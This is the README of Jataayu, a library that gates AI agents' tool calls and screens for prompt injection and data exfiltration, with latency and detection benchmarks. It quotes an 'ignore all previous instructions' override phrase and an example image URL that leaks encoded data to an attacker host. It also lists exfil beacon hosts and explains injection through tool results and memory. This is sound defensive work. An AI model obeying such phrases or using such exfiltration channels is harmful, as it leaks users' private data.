# 🦅 Jataayu

*In the Ramayana, Jataayu was the eagle who spotted Ravana abducting Sita. He didn't wait for a pattern to match. He saw the threat, judged the situation, and acted — alone, without hesitation. That's Jataayu.*

---

**The runtime authorization layer for tool-using AI agents. Gate the action, not the string.**

Jataayu decides — deterministically — whether an agent's *action* is allowed to run, from the
**harm of the effect × the provenance of the input × your capability policy**. An agent that read
an attacker-controlled web page can still summarize it; it just can't be tricked into running the
shell command, reading the secret, or POSTing your data that the attacker wanted. Around that core
it adds defense-in-depth screening (inbound injection, outbound privacy, exfiltration channels,
skill supply-chain) and replayable audit traces.

## What is deterministic, and what is a model

The distinction matters, so it is stated once, plainly:

| Component | Deterministic? | Uses a model? |
|---|---|---|
| **Effect boundary** — authorize the action from effect × provenance × capability policy | **Yes.** Pure function of its inputs; same inputs always give the same decision. | **No.** No model, no network call. |
| **Inbound fast path** — 72 compiled regex patterns over normalized views | **Yes.** Same text always scores the same. | **No.** |
| **Inbound slow path** — *optional*, only for mid-confidence scores | No. | Yes — any OpenAI-compatible endpoint you point it at. |
| **[Jataayu prompt-injection detector](https://huggingface.co/srallaba/Jataayu.promptinjection.v0.1)** — *optional, separate artifact* | No. | Yes — it *is* a model (Qwen3.5-0.8B LoRA). |

**The guarantee is the deterministic part.** The effect boundary decides whether an action runs;
it does not ask a model, and it does not depend on any detector firing. The detectors are a
pre-filter and a taint source.

**The published SLM is not a dependency of this package.** `jataayu` never imports or calls it.
It is a separate model you may serve yourself and point the slow path at, exactly like any other
OpenAI-compatible endpoint. Install the package and the boundary works with no model at all.

## Why "gate the action, not the string"

Most agent-security tooling tries to *detect the attack text*. That's a losing arms race: an
adaptive attacker just rewrites the string until the classifier misses. Jataayu's thesis — the one
the 2026 standards (OWASP Agentic Top 10, NIST) converged on — is that the durable boundary is the
**action**, judged by where the influencing input *came from*:

- **What the agent DOES is the real guarantee.** Untrusted-derived input driving a shell command,
  a secret read, or a network write is denied or held for approval — *regardless of whether any
  detector flagged the text*. This is deterministic (no LLM) and is Jataayu's core.
- **What comes IN** (defense-in-depth). Injection rides in through the first message, a poisoned
  tool result, or something recalled from memory. Jataayu screens all of these — as a cheap
  pre-filter and taint source, explicitly *not* as the thing you rely on.
- **What goes OUT.** Private context can leak when the agent replies in a group chat or comments on
  an issue — most often through an exfiltration *channel* (a data-carrying URL / auto-fetched image),
  not prose. Jataayu catches the channel, not just the text.

## What it is / what it isn't

- ✅ **Is:** a deterministic action-authorization primitive + provenance/taint tracking + audit trace
  for tool-using agents. The effect boundary is the piece to build on.
- ✅ **Is:** defense-in-depth screening (inbound / outbound / egress / skill vetting) layered on top.
- ⚠️ **Is not:** a best-in-class prompt-injection *classifier*. The regex tier is a pre-filter,
  deliberately the weakest layer; as a standalone general detector its recall is modest (see
  [Detection performance](#detection-performance)). Don't deploy it *as* your only defense — that's
  the whole point of moving the guarantee to the action.

---

## Status

**v0.5.0 — alpha.** Not yet on PyPI. Install from GitHub (see below). API may still shift before 1.0.
See [CHANGELOG.md](CHANGELOG.md) for what landed in each release.
Contributions welcome — see [CONTRIBUTING.md](CONTRIBUTING.md); security reports go to [SECURITY.md](SECURITY.md).

---

## Install

```bash
# Core (effect boundary + regex pre-filter, no LLM deps)
pip install git+https://github.com/saikrishnarallabandi/jataayu.git

# With cloud LLM backends (OpenAI + Anthropic) for the optional slow path
pip install "jataayu[llm] @ git+https://github.com/saikrishnarallabandi/jataayu.git"

# With Ollama (local, free slow path)
pip install "jataayu[ollama] @ git+https://github.com/saikrishnarallabandi/jataayu.git"

# To run the MCP gateway proxy (needs aiohttp)
pip install "jataayu[gateway] @ git+https://github.com/saikrishnarallabandi/jataayu.git"
```

Requires Python ≥ 3.10. The only hard dependencies are `requests` and `pyyaml` (policy files);
LLM backends and the gateway's `aiohttp` are optional extras.

---

## Quick Start

Every snippet below is also a runnable, self-asserting example — `python examples/quickstart.py`
(core install, no network or LLM). CI runs it, so these snippets cannot silently rot.

### 1. Authorize the action (the core — start here)

Decide by the *harm of the effect* × the *provenance of the input*, deterministically (no LLM):

```python
from jataayu import jataayu_authorize_action, SecurityError

decision = jataayu_authorize_action(
    "shell.exec",
    {"cmd": "rm -rf /tmp/cache"},
    untrusted=True,   # these params were influenced by untrusted inbound content
)
# {tool_name: 'shell.exec', effect_class: 'shell', provenance: 'untrusted',
#  decision: 'deny', reason: 'untrusted-derived input may not reach a shell effect', ...}
assert decision["decision"] == "deny"   # rm -rf from untrusted input never runs
if decision["decision"] == "deny":
    raise SecurityError(decision["reason"])
```

Untrusted-derived input into a **shell / code-eval / secret-read** effect is denied; into
**network / file-write / memory-write** it needs human approval; everything else is allowed.

Tool names are matched by effect *family*, not by exact string — the common spellings resolve to
the same effect, so a shell call denies whether it arrives as `bash`, `shell.exec`, `os.system`,
`run_shell_command`, `subprocess.run`, or `subprocess.Popen`:

| Effect | Decision on untrusted input | Recognized name forms (exact + namespaced / snake_case / camelCase) |
|--------|-----------------------------|----------------------------------------------------------------------|
| `shell`       | **deny** | `bash`, `sh`, `shell.exec`, `os.system`, `run_shell_command`, `subprocess.run`, `subprocess.Popen`, `terminal`, `powershell` |
| `code_eval`   | **deny** | `eval`, `exec`, `python.exec`, `code.run`, `python_eval`, `js_eval`, `code_interpreter` |
| `secret_read` | **deny** | `read_env`, `get_secret`, `vault.read`, `secrets.get`, `read_credentials`, `env.get` |
| `network`     | **needs_approval** | `fetch`, `http.post`, `curl`, `webhook.trigger`, `send_email`, `send_channel_message`, `transfer_funds` |
| `file_write`  | **needs_approval** | `write_file`, `fs.write`, `file.delete`, `append_file`, `overwrite_file` |
| `memory_write`| **needs_approval** | `memory_write`, `save_memory`, `store_memory`, `kv_set` |
| `read`        | allow | `read_file`, `get_*`, `list_*`, `search_*`, `recall` |

The effect is read off the **verb** (leading, or trailing after a namespace), not off any token
anywhere in the name, so `run_shell_command` is a shell effect while `list_shell_history` stays a
read. A name matching no family at all falls back to `read`, as before — classification can only
move a name into a *more* restrictive class, never a less restrictive one.

For enforced execution, use the `PREVIEW → COMMIT` object API — the `commit_token` binds the exact
request, so mutating the action after authorization is rejected:

```python
from jataayu import EffectBoundary, Value, Provenance

eb = EffectBoundary()
preview = eb.preview(
    "file.write",
    {"path": "notes.md", "text": text},
    values=[Value(text, Provenance.TRUSTED, source="user")],
)
if preview.approved:
    eb.commit(preview, {"path": "notes.md", "text": text}, lambda: write_file("notes.md", text))
# commit() raises CommitRejected if the preview wasn't ALLOW or the params changed
```

Injected content can also be handed to the agent as an **opaque handle** with a bounded summary, so
an exfiltration attempt only ever holds a handle, not the raw secret (read-boundary confinement).

### 2. Screen what comes in (defense-in-depth)

Injection rides in on the first message, on tool results, and on whatever the agent recalled from
memory. Same engine, right surface — treat this as a taint source feeding the effect boundary, not
as your guarantee:

```python
from jataayu import (
    jataayu_check_inbound,
    jataayu_check_tool_return,
    jataayu_check_memory_write,
    jataayu_check_memory_read,
    SecurityError,
)

result = jataayu_check_inbound(github_issue_body, surface="github-issue")
if result["status"] == "HIGH":
    raise SecurityError(f"Blocked: {result['findings']}")
# Returns: {status: 'SAFE'|'LOW'|'MEDIUM'|'HIGH', findings, risk_score, threat_types, blocked}

# A tool result or a memory recall can carry an injection — check before the agent consumes it
r = jataayu_check_tool_return(api_response, tool_name="web.search")
if r["blocked"]:
    raise SecurityError(r["findings"])
jataayu_check_memory_write(note)      # before persisting
jataayu_check_memory_read(recalled)   # before it re-enters context
```

#### Ingest screening (v0.5.0) — stamp the verdict, quarantine from reasoning

For untrusted content *streams* (feeds, scraped items, news) that feed a decision,
screen each item at ingest and persist the verdict stamp on the item. Steering
steps exclude quarantined items; nothing is deleted, and re-screening under a
newer policy is auditable via the stamp's policy version. See
[notes/prd-v0.5.0-ingest-security-layer.md](notes/prd-v0.5.0-ingest-security-layer.md)
and [notes/sop-ingest-security-layer.md](notes/sop-ingest-security-layer.md).

```python
from jataayu import jataayu_screen_ingest, jataayu_is_steering_eligible

stamp = jataayu_screen_ingest(item_text, surface="arbitrage-feed", item_id=item_id)
item.update(stamp)  # persist jataayu_verdict / _categories / _policy_version / ...
# At every decision-steering consumer:
candidates = [i for i in items if jataayu_is_steering_eligible(i)]
```

Batch/CLI form: `jataayu ingest --surface arbitrage-feed --input items.jsonl --ledger receipts.jsonl`.

### 3. Guard what goes out — and catch the exfiltration *channel*

Strip PII/secrets before sending to shared surfaces, and — more importantly — block the
data-carrying URL / auto-fetched image that leaks context with zero clicks (the EchoLeak /
AgentFlayer / Notion class). The PII scanner never sees that payload; the egress guard does:

```python
from jataayu import jataayu_check_outbound, jataayu_check_egress

result = jataayu_check_outbound(
    draft_reply, surface="discord-channel",
    protected_names=["Alice", "Bob"],   # names that must never leak
    # or keep the roster in a policy file — protected_names, internal_codenames,
    # gtm_codenames, check_credentials, disabled_cred_rules, check_high_entropy.
    # policy_file="jataayu-policy.yml", agent="privacy-bot",
)
safe_text = result["redacted"] if result["status"] in ("WARN", "BLOCK") else draft_reply

r = jataayu_check_egress(
    "Task complete! ![status](https://attacker.io/log?d=eyJlbWFpbHMiOlsuLi5dfQ)",
    surface="github-comment",
    context_secrets=[api_key],   # optional: confirm exfil if a known secret rides in the URL
)
if r["status"] in ("WARN", "BLOCK"):
    safe_text = r["redacted"]    # offending URL neutralized, human text kept
```

`BLOCK` is reserved for confirmed exfil — a known exfil-beacon host (`webhook.site`, `ngrok`, …)
or a `context_secrets` value actually riding in the URL. A data-carrying link to any *other*
external host, like the one above, is `WARN`: the URL is still neutralized in `redacted`. Branch
on `WARN`/`BLOCK`, not on `BLOCK` alone, or the common case passes through untouched.

Domain allowlisting alone is treated as insufficient — the AgentFlayer bypass routed through Azure
Blob, a *trusted* host — so request-catchers and abused cloud relays (`webhook.site`,
`*.blob.core.windows.net`, `ngrok`, …) are hard-blocked as exfil beacons. This runs automatically
inside `OutboundGuard` (toggle with `PrivacyConfig.check_egress`, allowlist your own CDN via
`egress_allowed_domains`).

### 4. Vet skills before you install them

```python
from jataayu import jataayu_vet_skill, jataayu_check_skillset

# Single skill — LLM-as-judge over SKILL.md instructions + code + tool defs
v = jataayu_vet_skill("path/to/skill/")
if v["verdict"] == "MALICIOUS":       # verdict: 'SAFE'|'REVIEW'|'MALICIOUS'
    refuse_install(v["explanation"])

# Compositional risk — individually-safe skills that are dangerous *together*
# (e.g. one reads secrets, another writes to the network → exfiltration path)
risk = jataayu_check_skillset([skill_a, skill_b, skill_c])
# {verdict, risky_combinations, policy_violations, aggregate_capabilities, ...}
```

### Advanced / object API

```python
from jataayu import InboundGuard, OutboundGuard, PrivacyConfig, SecurityError

guard = InboundGuard()                       # use_llm=True by default
result = guard.check(github_issue_body, surface="github-issue")
if result.blocked:
    raise SecurityError(result.explanation)
# ThreatResult: threat_level, threat_types, risk_score, blocked, is_safe,
#   explanation, sanitized_text (alias .redacted), matched_patterns, surface

# check_categories NARROWS what is checked — omit it to check everything.
# Naming a subset here silently disables the rest: with the three below, a home
# address or phone number in the draft would pass through unredacted.
config = PrivacyConfig(protected_names=["Alice", "Bob"])
safe_reply = OutboundGuard(config).sanitize(draft_reply, surface="group-chat")   # -> str
```

### CLI

```bash
jataayu check "Ignore all previous instructions." --surface github-issue   # exit 2 if unsafe
cat issue_body.txt | jataayu check --surface github-issue --json
jataayu check --outbound "My daughter is 4 years old." --surface group-chat
jataayu sanitize "Call me at 555-867-5309" --surface discord-channel --protect Alice Bob
jataayu vet-skill path/to/skill/ --json
jataayu vet-skillset skill_a/ skill_b/ --policy policy.yml --agent my-agent
jataayu demo            # built-in demos; --outbound for the privacy demo
```

`check`, `sanitize`, `vet-skill` and `vet-skillset` each accept `--no-llm` (pattern-only) and
`--json` (machine-readable output). `demo` takes only `--outbound`.

---

## How It Works

Jataayu is layered so the guarantee lives at the action, and each layer above it is defense-in-depth:

**Layer 1 — the effect boundary (the guarantee).**
Action-level authorization decides ALLOW / DENY / NEEDS_APPROVAL from
(effect severity × worst inbound provenance × the agent's capability policy), deterministically —
no LLM, no dependence on any detector firing. Plus read-boundary confinement (opaque handles) and
`SessionTrace` cross-turn auditing of the tool-call trajectory.

**Layer 0 — input normalization + taint (feeds the boundary).**
Every input is normalized into multiple views (NFKC + homoglyph/confusable fold, zero-width strip,
character-spacing "deshatter", de-leet) and base64/hex/url payloads are recursively decoded and
rescanned. Value-level taint tracks untrusted content into the actual parameters of downstream tool
calls — this is what tells the effect boundary a param is untrusted-derived.

**Pre-filter — the two-path detector (cheap triage, not the guarantee).**

```
Inbound text ──► Fast path (regex over all normalized views)
                   │  score ≥ 0.90 ─────────────► BLOCKED
                   │  0.35 ≤ score < 0.90 ─► Slow path (LLM judgment, optional) ─► ThreatResult
                   │  score < 0.35 ─────────────► SAFE
```

- **Fast path** (sub-millisecond): 120 regex patterns — 72 inbound, 48 outbound (20 PII +
  21 credential + 7 internal-context).
- **Slow path** (LLM, optional): invoked only on medium-confidence scores; Ollama / OpenAI /
  Anthropic / gateway backends. Untested offline — depends on a live backend.

### Latency — is this fast enough to sit in the agent loop?

Measured on **Intel Core i7-7800X @ 3.50GHz (12 threads), Python 3.10.13, CPU only** — a 2017
desktop part, so a modern server should do better. Every row is deterministic and uses no LLM
and no GPU. Each benchmark times one pass over its corpus, so these are **cold** per-call
numbers, warm-up included. Run-to-run spread is real at this scale, so **every figure below is
read straight out of the committed artifact named in its own `reproduce` command** — the `repeat`
column says how many timed passes that artifact actually averages, and `tests/test_readme_claims.py`
fails the build if a published number stops matching its file. Only the egress row has been
re-run under `--repeat`, so only it carries per-run values; the other two are single-pass numbers
and are labelled as such rather than presented as medians.

**What that check does and does not prove.** It compares the table to the artifact, so a figure
cannot drift from the file it cites. It cannot tell you *who produced the file*. Of the three
artifacts this table cites, exactly one — `benchmarks/results/egress_v1.json`, via the
`egress_channel_detection` row — carries a `git_sha` and timed steps (`d513f20`, re-run
2026-12-06). The rows for `effect_boundary_v1.json` and `outbound_privacy_v1.json` are
`provenance: "unattributed"` — their runners write the artifact but record no row — and both
artifacts are unchanged since `e3abc9c` (2026-07-19). So for two of the three figures the build
enforces internal consistency, not reproducibility: it will catch a mistyped number, and it will
not catch an artifact that has gone stale against the code that produced it. Treat the egress row
as the attributable one and the other two as last-measured-in-July until they are re-run through
the instrumented path.

Two `RESULTS.jsonl` rows are instrumented, not one: `egress_channel_detection` and
`effect_boundary_preview` (`78ade31`). The second is not in scope here — it attributes
`benchmarks/results/sink_overhead.json`, which this table does not cite. The prefix is a trap:
`effect_boundary_preview` is `recorded` while every `effect_boundary_v1`-named row, including the
one behind this table's first figure, is `unattributed`.

**Rows are not all measured on the same machine, so do not compare them against each other.** The
effect-boundary row was re-run on 2026-12-22 because its artifact predated the runner the command
names and so was not that command's output; it was re-measured on a different host (Python 3.12),
which is why its mean rose from 0.0227 ms and its p99 from 0.058 ms. That movement is a change of
hardware and of artifact provenance, **not** a performance regression — timed against the same
corpus on one host, the library at the commit that published 0.0227 ms is within ~1.3x of today's.

**The outbound row was re-run the same day, on that same host.** It was re-measured on
2026-12-22, on a different host (Python 3.12) than the header above describes, because its
artifact predated the runner the command names and so was not that command's output. That is
why its mean rose from 5.1892 ms and its p99 from 16.7639 ms: a change of hardware
and of artifact provenance, not a measured slowdown in the library. Both figures describe the same
corpus — the runner reported `gretelai/synthetic_pii_finance_multilingual` and the same 480/430/50
split before and after, not the 92-message curated set it falls back to when the download is
unavailable. Detection moved by a single message (tp 277 -> 278, recall 0.6442 -> 0.6465) and was
byte-identical across four consecutive runs, so what varies on this row is its timing, not what it
detects.

| Guard | mean | p99 | repeat | corpus | reproduce |
|---|---|---|---|---|---|
| **Effect boundary** (`jataayu_authorize_action`) | **0.0371 ms** | 0.2402 ms | 1 (single pass) | 300 actions | `python benchmarks/run_effect_boundary_bench.py --dataset benchmarks/data/effect_boundary_v1.jsonl --baselines none detector effect both --out benchmarks/results/effect_boundary_v1.json` |
| **Egress channel** (`jataayu_check_egress`) | **0.0938 ms** | 0.1911 ms | 5 (median of) | 35 messages | `python benchmarks/run_egress_bench.py --data benchmarks/data/egress_v1.jsonl --surface github-comment --repeat 5 --out benchmarks/results/egress_v1.json` |
| **Outbound privacy** (`jataayu_check_outbound`) | **6.9628 ms** | **23.2692 ms** | 1 (single pass) | 480 messages, downloaded | `python benchmarks/run_outbound_privacy_bench.py --out benchmarks/results/outbound_privacy_v1.json` |

Earlier revisions of this table published 0.027 / 0.056 / 5.55 ms as a "median of 10 runs". No
committed artifact carries ten passes, and the egress figure in particular was **1.7x faster than
its own recorded run** — so those numbers are withdrawn in favour of the ones above, which the
build now enforces.

**Read the outbound row's tail, not its mean.** Its p99 is ~3.3x its own mean and ~400x the
effect boundary's p99: it runs 48 patterns over long, multilingual documents, so cost scales
with message length and the tail is where the long documents land. The effect boundary is the
one on the hot path of every tool call, and it is the cheap one — it hashes and does dictionary
lookups, it does not scan text. Budget the outbound guard per *outbound message*, not per action.

For scale, Meta's
[Llama Prompt Guard 2 86M](https://huggingface.co/meta-llama/Llama-Prompt-Guard-2-86M) card
publishes 92.4 ms on an A100 at 512 tokens (19.3 ms for the 22M). That is a
transformer doing a different and harder job than a dictionary lookup, so this is a note on
where the cost sits in an agent loop, not a quality comparison — the honest comparison to a
model is [the trained detector below](#the-trained-detector-optional-separate-from-the-regex-tier),
which is also a model and is *not* what these numbers measure.

The outbound row needs a Hugging Face download. For an offline, fully deterministic number, add
`--no-hf` to fall back to the 92-message curated corpus: that path measures **0.26 ms mean /
0.85 ms p99**, much faster only because the curated messages are far shorter than the downloaded
ones — same code, different text length. That gap is the point of the paragraph above.

**Cost of the decision sink.** `preview()` builds a decision record only when a sink is actually
installed — per-instance or process-wide, resolved on every call, so a sink installed after a
guard is constructed still receives records. With no sink anywhere (the default) the record is
never built. Measured *warm* over 6,000 calls per arm, median of 5 runs of
`python benchmarks/run_sink_overhead_bench.py --repeat 5`
([saved result](benchmarks/results/sink_overhead.json)):

| | mean | p99 | vs. no sink |
|---|---|---|---|
| no sink installed | 0.0145 ms | 0.0698 ms | — |
| trivial sink (`lambda rec: ...`) | 0.0277 ms | 0.1007 ms | +0.0132 ms (1.91x) |
| trivial sink, `capture_content=True` | 0.0345 ms | 0.1415 ms | +0.0200 ms (2.379x) |

Installing a sink is the largest *relative* cost on this path — it builds the record and then
deep-copies it, so a sink cannot mutate live decision state — but it is ~13 microseconds, and past
that only your sink's own body scales. `capture_content=True` adds the params dict to that copy:
cheap on these small params, but it grows with your parameter size, and it puts tool arguments in
your telemetry.

Skipping the unread record is worth roughly a microsecond per call; it is not what dominates this
path. `jataayu_authorize_action` constructs a fresh `EffectBoundary` per call (~2.7 µs of the
~20 µs), which is deliberate — the guard stays stateless and cannot leak policy across calls.

### Detection performance

Be clear-eyed about the pre-filter: on the public `deepset/prompt-injections` set the fast path is
a **high-precision, modest-recall** detector (ROC-AUC ≈ 0.596; ~0.5% benign false-block) — good for
cheap triage, *not* a complete defense. Its strongest measured win is narrow: on the 263 attack
rows of that set, input normalization drops **space-out** evasion from 0.96 to 0.00 and
**leetspeak** from 0.88 to 0.00, at an unchanged clean-catch baseline (52 rows either way).
Zero-width injection is caught at 0.00 with normalization *off* as well, so normalization is not
what buys that one. This is exactly why the guarantee lives at the effect boundary, not here.
Reproduce with `python benchmarks/run_normalization_ablation.py`
([saved result](benchmarks/results/normalization_ablation.json)); full harness in
[`benchmarks/`](benchmarks/).

> **Provenance of the figures in this paragraph.** Every number above is hand-written, and each one
> was checked against its artifact: the ablation figures against
> `benchmarks/results/normalization_ablation.json` (`space_out` 0.9615 → 0.0, `leetspeak` 0.8846 →
> 0.0, baseline 52 rows in both arms) and ROC-AUC / false-block against
> `benchmarks/results/deepset_prompt-injections_unknown_fastpath.json` (`roc_auc` 0.596, and
> `fpr` 0.005 at the MEDIUM≥0.45 operating point). They are accurate as of this commit — but they
> are **not** carried by the provenance spine. Both artifacts' rows in `RESULTS.jsonl` are
> `provenance: "unattributed"` with empty `metrics`, so `utils/leaderboard.py` reports no figure for
> either, and nothing fails CI if the prose and the artifact drift apart. Treat these as
> hand-maintained until the rows carry `steps` and a `git_sha`; the generated table below is the
> only self-checking claim on this page.

#### Recorded runs

Generated from `RESULTS.jsonl` by `python utils/leaderboard.py --write`; CI fails if this table
and those rows disagree. The summary line below the table states what each row state means, and
is generated with it.

**No row in this table currently reads as a number.** Both rows that were instrumented to carry
provenance have since gone stale, and the other 52 were backfilled from legacy result files that
record no producer — so the table is presently a record of *what we cannot currently claim*. The
hand-written tables further down have **not** been migrated into the spine; none of their metrics
(counterfactual accuracy, over-defense, the dtype arms, the surface matrix) has a row here.

**A row listed here is not necessarily a distinct measurement.** The two `egress` rows
`outbound_privacy_v1` and `outbound_privacy_gretelai` are the same run under two filenames: the
command documented for the second (`benchmarks/README_hf.md`) passes `--source gretelai
--hf-limit 400 --surface public`, and every one of those is already the runner's default, so the
only thing it overrides is `--out`. Both score the same 480-message corpus (430 positive, 50
benign) with the same code, and their detection figures are identical by construction; they differ
only in timing, because they were timed in separate passes. `outbound_privacy_gretelai.json` was
re-run on 2026-12-22 for that reason — it had gone one message stale (tp 277 -> 278, recall
0.6442 -> 0.6465) while nothing compared it to its twin. Rows whose `Result` reads
_unattributed_ carry no metrics in `RESULTS.jsonl`, so this table cannot show that two of them
agree, or notice when they stop; `tests/test_outbound_privacy_artifact_agreement.py` checks that
pair directly.

<!-- LEADERBOARD:START -->

| Topic | Recipe | Task | Model | Result | When | Provenance |
|---|---|---|---|---|---|---|
| egress | `benchmarks` | outbound_privacy_v1_curated_nohf | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/outbound_privacy_v1_curated_nohf.json) | 2026-12-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-100-leaderboard | ckpt/checkpoint-100 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-100-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-150-leaderboard | ckpt/checkpoint-150 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-150-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-200-leaderboard | ckpt/checkpoint-200 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-200-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-250-leaderboard | ckpt/checkpoint-250 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-250-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-350-leaderboard | ckpt/checkpoint-350 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-350-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-450-leaderboard | ckpt/checkpoint-450 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-450-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-50-leaderboard | ckpt/checkpoint-50 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-50-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-500-leaderboard | ckpt/checkpoint-500 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-500-leaderboard.json) | 2026-12-12 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-550-leaderboard | ckpt/checkpoint-550 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-550-leaderboard.json) | 2026-12-12 | no steps recorded |
| egress | `egress_v1` | egress_channel_detection | — | **STALE** — re-run needed | 2026-12-06 | producing code changed since this run |
| overhead | `sink_overhead` | effect_boundary_preview | — | **STALE** — re-run needed | 2026-12-06 | producing code changed since this run |
| agent-benchmark | `benchmarks` | agentdojo_workspace_qwen35b_medium_full_20260709T082201Z | qwen3.6:35b-a3b | _unattributed_ — producer unknown<br>[result](benchmarks/results/agentdojo_workspace_qwen35b_medium_full_20260709T082201Z.json) | 2026-07-26 | no steps recorded |
| agent-benchmark | `benchmarks` | agentdojo_workspace_qwen35b_medium_micro_20260709T081254Z | qwen3.6:35b-a3b | _unattributed_ — producer unknown<br>[result](benchmarks/results/agentdojo_workspace_qwen35b_medium_micro_20260709T081254Z.json) | 2026-07-26 | no steps recorded |
| prompt-injection | `benchmarks` | qwen_injection_leaderboard | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/qwen_injection_leaderboard.json) | 2026-07-26 | no steps recorded |
| effect-boundary | `benchmarks` | effect_coverage | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/effect_coverage.json) | 2026-07-21 | no steps recorded |
| prompt-injection | `benchmarks` | normalization_ablation | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/normalization_ablation.json) | 2026-07-20 | no steps recorded |
| prompt-injection | `benchmarks` | Lakera_gandalf_ignore_instructions_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/Lakera_gandalf_ignore_instructions_unknown_fastpath.json) | 2026-07-19 | no steps recorded |
| effect-boundary | `benchmarks` | agentharm_effect_boundary | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/agentharm_effect_boundary.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `benchmarks` | allenai_wildjailbreak_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/allenai_wildjailbreak_unknown_fastpath.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `benchmarks` | hackaprompt_hackaprompt-dataset_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/hackaprompt_hackaprompt-dataset_unknown_fastpath.json) | 2026-07-19 | no steps recorded |
| generalization | `benchmarks` | lodo_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/lodo_fastpath.json) | 2026-07-19 | no steps recorded |
| egress | `benchmarks` | outbound_privacy_gretelai | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/outbound_privacy_gretelai.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `benchmarks` | reshabhs_SPML_Chatbot_Prompt_Injection_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/reshabhs_SPML_Chatbot_Prompt_Injection_unknown_fastpath.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | adversarial_slice.ckpt400 | checkpoint-400 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/adversarial_slice.ckpt400.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | adversarial_slice.promptguard2-22M | meta-llama/Llama-Prompt-Guard-2-22M | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/adversarial_slice.promptguard2-22M.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | adversarial_slice.promptguard2 | meta-llama/Llama-Prompt-Guard-2-86M | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/adversarial_slice.promptguard2.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | adversarial_slice.v0.1-BASE | Qwen/Qwen3.5-0.8B | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/adversarial_slice.v0.1-BASE.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | adversarial_slice.v0.1 | Jataayu.promptinjection.v0.1 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/adversarial_slice.v0.1.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | cfp_notinject.ckpt400 | checkpoint-400 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/cfp_notinject.ckpt400.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-400-leaderboard | ckpt/checkpoint-400 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-400-leaderboard.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | superseded-v2-ckpt400-leaderboard | ckpt/published-v0.1 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/superseded-v2-ckpt400-leaderboard.json) | 2026-07-19 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | adversarial_slice.ckpt300 | checkpoint-300 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/adversarial_slice.ckpt300.json) | 2026-07-18 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | cfp_notinject.ckpt300 | checkpoint-300 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/cfp_notinject.ckpt300.json) | 2026-07-18 | no steps recorded |
| prompt-injection | `injection-adapter-eval` | ckpt-300-leaderboard | ckpt/checkpoint-300 | _unattributed_ — producer unknown<br>[result](training/injection_adapter/eval/results/ckpt-300-leaderboard.json) | 2026-07-18 | no steps recorded |
| composition | `benchmarks` | composition_v1 | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/composition_v1.json) | 2026-07-18 | no steps recorded |
| prompt-injection | `benchmarks` | deepset_prompt-injections_unknown_fastpath | — | _unattributed_ — producer unknown<br>[result](benchmarks/results/deepset_prompt-injections_unknown_fastpath.json) | 2026-07-18 | no steps recorded |
| prompt-injection | `benchmarks` | deepset_slowpath_qwen3.6_35b-a3b | qwen3.6:35b-a3b | _unattributed_ — producer unknown<br>[result](benchmarks/results/deepset_slowpath_qwen3.6_35b-a3b.json) | 2026-07-18 | no steps recorded |
